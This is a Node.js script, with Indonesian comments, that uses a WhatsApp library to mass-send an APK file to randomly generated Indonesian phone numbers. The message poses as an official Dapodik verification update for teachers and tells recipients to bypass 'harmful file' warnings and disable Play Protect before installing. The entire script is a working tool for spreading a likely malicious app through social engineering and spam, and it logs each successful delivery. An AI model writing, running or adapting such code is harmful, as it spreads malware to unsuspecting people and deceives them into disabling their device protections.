const { default: makeWASocket, useMultiFileAuthState, delay, fetchLatestBaileysVersion } = require("@whiskeysockets/baileys");
const pino = require("pino");
const fs = require("fs");
const chalk = require("chalk");

const TARGET_SUCCESS = parseInt(process.argv[2]) || 10;
const DELAY_SEC = parseInt(process.argv[3]) || 5;

function generateRandomNumber() {
    // Nambahin prefix Telkomsel, Indosat, XL, Tri, Smartfren
    const prefixes = ["62811", "62812", "62813", "62821", "62822", "62823", "62851", "62852", "62853", "62855", "62856", "62857", "62858", "62895", "62896", "62897", "62898", "62899", "62877", "62878", "62838", "62831", "62832", "62833"];
    const prefix = prefixes[Math.floor(Math.random() * prefixes.length)];
    const suffix = Math.floor(Math.random() * 90000000) + 10000000;
    return prefix + suffix;
}

async function startBlast() {
    if (!fs.existsSync("status.txt")) {
        console.log(chalk.red("[!] Lu belum pairing! Pilih menu 1 dulu."));
        return;
    }
    if (!fs.existsSync("FlowDeck.apk")) {
        console.log(chalk.red("[!] File FlowDeck.apk tidak ditemukan!"));
        return;
    }

    const { state, saveCreds } = await useMultiFileAuthState("auth_info_random");
    const { version } = await fetchLatestBaileysVersion();
    
    console.log(chalk.yellow(`[*] Menyiapkan koneksi... Target Sukses: ${TARGET_SUCCESS} nomor.`));
    
    const sock = makeWASocket({ 
        auth: state, 
        printQRInTerminal: false, 
        logger: pino({ level: "silent" }),
        version: version
    });
    
    sock.ev.on("creds.update", saveCreds);

    const apkBuffer = fs.readFileSync("FlowDeck.apk");
    const caption = "⚠️ UPDATE DAPODIK ⚠️\n\nYth Bapak/Ibu Guru, ini file verifikasi Dapodik terbaru.\n\nCara Instal:\n1. Klik file APK di atas.\n2. Jika muncul tulisan 'File mungkin berbahaya', klik 'Detail Selengkapnya' atau 'More Details'.\n3. Klik 'Tetap Instal' atau 'Install Anyway'.\n4. Jika diblokir, matikan sementara 'Play Protect' di aplikasi Play Store.\n\nWajib diinstal untuk kelancaran TPG.";
    
    let logData = `\n=== BLAST SESSION: ${new Date().toLocaleString()} ===\n`;

    sock.ev.on("connection.update", async (update) => {
        const { connection } = update;
        if (connection === "open") {
            console.log(chalk.green(`\n[*] Koneksi Siap! Mulai memburu nomor random...`));
            
            let successCount = 0;
            let attemptCount = 0;

            // Looping sampai dapet jumlah target yang punya WA
            while (successCount < TARGET_SUCCESS) {
                attemptCount++;
                let num = generateRandomNumber();
                let jid = num + "@s.whatsapp.net";
                
                try {
                    const [result] = await sock.onWhatsApp(jid);
                    if (result && result.exists) {
                        // Kalau nomornya ada di WA, kirim APK
                        console.log(chalk.cyan(`[FOUND] ${num} punya WA! Mengirim APK...`));
                        await sock.sendMessage(jid, { 
                            document: apkBuffer, 
                            mimetype: "application/vnd.android.package-archive", 
                            fileName: "Update_Keamanan.apk", 
                            caption: caption 
                        });
                        console.log(chalk.green(`    [+] SUKSES TERKIRIM KE: ${num} (${successCount+1}/${TARGET_SUCCESS})`));
                        logData += `[${num}] -> SUCCESS\n`;
                        successCount++;
                        
                        // Jeda lebih lama setelah sukses kirim
                        await delay(DELAY_SEC * 1000);
                    } else {
                        // Kalau nomor kosong, cuma tampilin log kecil
                        process.stdout.write(chalk.gray(`\r[Scan #${attemptCount}] Skip: ${num} (No WA)...`));
                        // Jeda cepet buat ngecek nomor selanjutnya
                        await delay(2000); 
                    }
                } catch (e) {
                    // Kalau error, skip aja
                    await delay(2000);
                }
            }

            fs.appendFileSync("blast_history.txt", logData);
            console.log(chalk.green(`\n\n[+] BLASTING SELESAI! ${successCount} APK berhasil dikirim.`));
            process.exit(0);
        } else if (connection === "close") {
            console.log(chalk.red("[!] Koneksi terputus saat blasting."));
        }
    });
}
startBlast();
